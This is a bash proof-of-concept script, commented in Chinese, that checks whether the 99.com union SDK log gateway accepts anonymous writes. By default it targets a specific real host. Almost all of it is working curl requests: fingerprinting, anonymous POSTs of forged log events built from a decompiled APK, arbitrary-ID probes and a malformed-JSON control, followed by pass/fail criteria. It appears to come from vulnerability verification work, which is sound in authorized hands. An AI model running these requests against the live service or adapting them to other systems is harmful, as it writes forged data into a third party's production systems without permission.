#!/usr/bin/env bash
# 99.com union SDK 日志网关 未授权写入 验证脚本
# 用法: bash hwunisdk_v3_log_unauth.sh https://hwunisdk-line1.99.com
# 说明: 纯读+最小写入取证；第 3 步负控是判定"不是空壳 200"的关键。

HOST="${1:-https://hwunisdk-line1.99.com}"
HOST="${HOST%/}"

echo "===== 0. 指纹：确认是目标方网关（注意 x-nd-cache 响应头）====="
curl -sS -i -m 15 "$HOST/v3/common/trace" | sed -n '1,12p'
echo

echo "===== 1. trace 路由匿名可写（GET，任意体）====="
curl -sS -i -m 15 "$HOST/v3/common/trace" \
  -H 'Content-Type: application/json'
echo
echo "--- POST 同样匿名 ---"
curl -sS -i -m 15 -X POST "$HOST/v3/common/trace" \
  -H 'Content-Type: application/json' -d '{}'
echo

echo "===== 2. 有效事件体 POST（字段取自 APK classes.dex 的拼装格式串）====="
curl -sS -i -m 15 -X POST "$HOST/v3/1000/app/600020/log" \
  -H 'Content-Type: application/json' \
  -d '{"AppID":"600020","ChannelCode":"1000","Platform":"android","DeviceID":"PAX-TEST-1","DeviceModel":"test","ServerID":"","AccountID":"","UserID":"","EventID":"pax_test","EventValue":"pax","CreateTime":"2026-11-09 23:49:00"}'
echo

echo "===== 3. 负控 A：channel/appId 不做校验（任意取值仍 success）====="
for p in "/v3/abc/app/xxx/log" "/v3/1000/app/1/log" "/v3/1000/app/xxx/log"; do
  printf '%-28s -> ' "$p"
  curl -sS -m 15 -X POST "$HOST$p" -H 'Content-Type: application/json' -d '{}'
  echo
done

echo "===== 4. 负控 B：非法 JSON 必须返回 code=400 CODEC（证明真解析请求体）====="
curl -sS -i -m 15 -X POST "$HOST/v3/1000/app/600020/log" \
  -H 'Content-Type: application/json' -d 'garbage'
echo

# ---------- 判据 ----------
# 成立:
#   GET/POST /v3/common/trace            -> 200 {"code":1,"message":"success"}
#   POST /v3/{任意}/{app}/{任意}/log     -> 200 {"code":1,"message":"success"}
#   POST 同路径 body=garbage             -> 200 {"code":400,"reason":"CODEC","message":"body unmarshal proto: ..."}
# 不成立 / 常见误判:
#   * 全部路径都 200 且 body=garbage 也返回 success     -> 外层网关/SPA 统一兜底，未进业务，不能算漏洞
#   * body=garbage 返回 400 但业务体返回 4xx/401          -> 有鉴权，只是缺参数
#   * 返回 200 但 code 非 1（如 code=400/1001）           -> 未受理，按业务错误码处理
#   * 需要 X-Nd-Cache / 特定 Host 才 200                  -> 走错 vhost，换回原域名
